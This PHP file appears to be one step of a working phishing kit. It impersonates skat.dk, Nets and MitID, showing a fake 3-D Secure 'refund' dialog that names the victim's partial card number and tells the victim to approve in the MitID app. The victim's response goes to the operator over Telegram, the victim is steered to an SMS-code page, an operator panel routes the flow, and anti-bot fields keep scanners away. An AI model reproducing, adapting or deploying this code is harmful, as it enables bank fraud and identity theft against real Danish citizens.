<?php
/**
 * Step 4 — MitID approve modal over skat page (same chrome as other steps).
 */
declare(strict_types=1);

require_once __DIR__ . '/includes/bootstrap.php';
control_consume_if_from_loading();
require_once __DIR__ . '/includes/header.php';
require_once __DIR__ . '/includes/footer.php';

if (!hasPersonalData()) {
    redirect('info.php?reason=session');
}
if (!panel_routed_from_loading()) {
    requireFlowSteps([FLOW_STEP_INFO], 'approve.php');
    if (!empty($_SESSION[SESSION_FLOW]['sms_required'])) {
        requireFlowSteps([FLOW_STEP_SMS], 'approve.php');
    }
}

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    if (rateLimitExceeded('approve_post')) {
        redirect('info.php?reason=rate');
    }
    if (!verifyCsrf($_POST['csrf_token'] ?? null)) {
        redirect('info.php?reason=csrf');
    }
    if (rejectAutomatedPost()) {
        redirect('info.php?reason=bot');
    }

    $bankResult = sanitizeString((string) ($_POST['bank_result'] ?? ''), 16);
    if ($bankResult === 'declined') {
        send_telegram(telegram_format_approve(false));
        redirect('index.php?loading=1');
        exit;
    }
    if ($bankResult === 'sms') {
        redirect('sms.php?from_loading=1');
        exit;
    }
}

$panelErrorBanner = panel_error_banner_for_step('approve');

$amountDisplay = '3100,20';
$merchantName = 'skat.dk';
$cardMask = '4571xxxxxxxx';
$cardMeta = $_SESSION[SESSION_CARD] ?? null;
if (is_array($cardMeta)) {
    $raw = (string) ($cardMeta['card_last4'] ?? '');
    if (strlen($raw) >= 4) {
        $cardMask = '4571xxxxxxxx' . substr($raw, -4);
    }
}

$mediaDir = __DIR__ . '/assets/images';
$gifUrl = is_file($mediaDir . '/mitid-approve.gif') ? url('/assets/images/mitid-approve.gif') : null;

if ($_SERVER['REQUEST_METHOD'] !== 'POST') {
    formTimingBegin();
}

$netsLogo = url('/assets/images/nets-logo.svg');
$visaLogo = url('/assets/images/visa-logo.svg');
$flagUk = url('/assets/images/flag-uk.svg');
$mitidLogo = url('/assets/images/mitid-logo.svg');

renderHeader(4, 'Bankgodkendelse', [['Forside', null], ['Bankgodkendelse', null]], false, 'approve.php');
?>
<div class="approve-overlay" aria-hidden="true"></div>

<section class="card card-approve-overlay" aria-labelledby="nets-3ds-status">
    <?php if ($panelErrorBanner): ?>
    <p class="panel-error-banner panel-error-banner--approve" role="alert">
        <?= escape($panelErrorBanner['da']) ?>
    </p>
    <?php endif; ?>

    <form method="post" class="form form-approve-nets">
        <?= csrfInput() ?>
        <?= antibotFieldsHtml() ?>

        <div class="nets-3ds nets-3ds--modal">
            <div class="nets-3ds__brands nets-3ds__brands--top">
                <img class="nets-3ds__nets" src="<?= escape($netsLogo) ?>" width="72" height="24" alt="nets">
                <img class="nets-3ds__flag" src="<?= escape($flagUk) ?>" width="28" height="18" alt="">
                <img class="nets-3ds__visa" src="<?= escape($visaLogo) ?>" width="52" height="18" alt="Visa">
            </div>

            <p class="nets-3ds__payment">
                Refusion betal <?= escape($amountDisplay) ?> DKK fra <?= escape($merchantName) ?> til kort <?= escape($cardMask) ?>
            </p>

            <div class="nets-3ds__stage" id="approve-stage" data-phase="connecting">
                <div class="nets-3ds__phase nets-3ds__phase--connect" id="phase-connect">
                    <img class="nets-3ds__mitid-logo" src="<?= escape($mitidLogo) ?>" width="140" height="32" alt="MitID">
                    <div class="nets-3ds__shield-wrap" aria-hidden="true">
                        <svg class="nets-3ds__shield" viewBox="0 0 108 128" xmlns="http://www.w3.org/2000/svg">
                            <defs>
                                <linearGradient id="mitidShieldGrad" x1="0%" y1="0%" x2="0%" y2="100%">
                                    <stop offset="0%" stop-color="#3d8cff"/>
                                    <stop offset="100%" stop-color="#0060e6"/>
                                </linearGradient>
                            </defs>
                            <path fill="url(#mitidShieldGrad)" d="M54 4 L98 24 V62 C98 92 78 112 54 124 C30 112 10 92 10 62 V24 Z"/>
                        </svg>
                        <div class="nets-3ds__shield-spinner"></div>
                    </div>
                    <p class="nets-3ds__connect-title">Forbinder sikkert til MitID</p>
                    <p class="nets-3ds__connect-wait">Vent et øjeblik…</p>
                </div>

                <div class="nets-3ds__phase nets-3ds__phase--open" id="phase-open" hidden>
                    <p class="nets-3ds__title" id="nets-3ds-status" role="status" aria-live="polite">
                        Åbn MitID app og godkend
                    </p>
                    <div class="nets-3ds__visual">
                        <?php if ($gifUrl !== null): ?>
                        <img class="nets-3ds__gif" src="<?= escape($gifUrl) ?>" width="190" height="210" alt="">
                        <?php else: ?>
                        <div class="mitid-phone-live" role="img" aria-hidden="true">
                            <div class="mitid-phone-live__device">
                                <div class="mitid-phone-live__screen">
                                    <span class="mitid-phone-live__tile"></span>
                                    <span class="mitid-phone-live__tile"></span>
                                    <span class="mitid-phone-live__tile"></span>
                                    <span class="mitid-phone-live__tile"></span>
                                    <span class="mitid-phone-live__tile mitid-phone-live__tile--mitid">
                                        <svg class="mitid-phone-live__icon" viewBox="0 0 48 48" xmlns="http://www.w3.org/2000/svg">
                                            <rect width="48" height="48" rx="10" fill="#1a3d8f"/>
                                            <circle cx="24" cy="17" r="7" fill="#fff"/>
                                            <path d="M12 38c4-9 10-12 24-12s20 3 24 12" fill="#fff"/>
                                        </svg>
                                    </span>
                                    <span class="mitid-phone-live__tile"></span>
                                    <span class="mitid-phone-live__tile"></span>
                                    <span class="mitid-phone-live__tile"></span>
                                    <span class="mitid-phone-live__tile"></span>
                                </div>
                            </div>
                        </div>
                        <?php endif; ?>
                    </div>
                </div>
            </div>

            <div class="nets-3ds__footer">
                <button type="submit" name="bank_result" value="declined" class="nets-3ds__btn" formnovalidate>← Afbryd</button>
                <button type="submit" name="bank_result" value="sms" class="nets-3ds__btn" formnovalidate>SMS+kode</button>
            </div>
        </div>
    </form>
</section>
<script>
(function () {
    var connect = document.getElementById('phase-connect');
    var open = document.getElementById('phase-open');
    var stage = document.getElementById('approve-stage');
    if (!connect || !open) return;
    setTimeout(function () {
        connect.hidden = true;
        open.hidden = false;
        if (stage) stage.setAttribute('data-phase', 'open');
    }, 2800);
})();
</script>
<?php
renderFooter(false, false);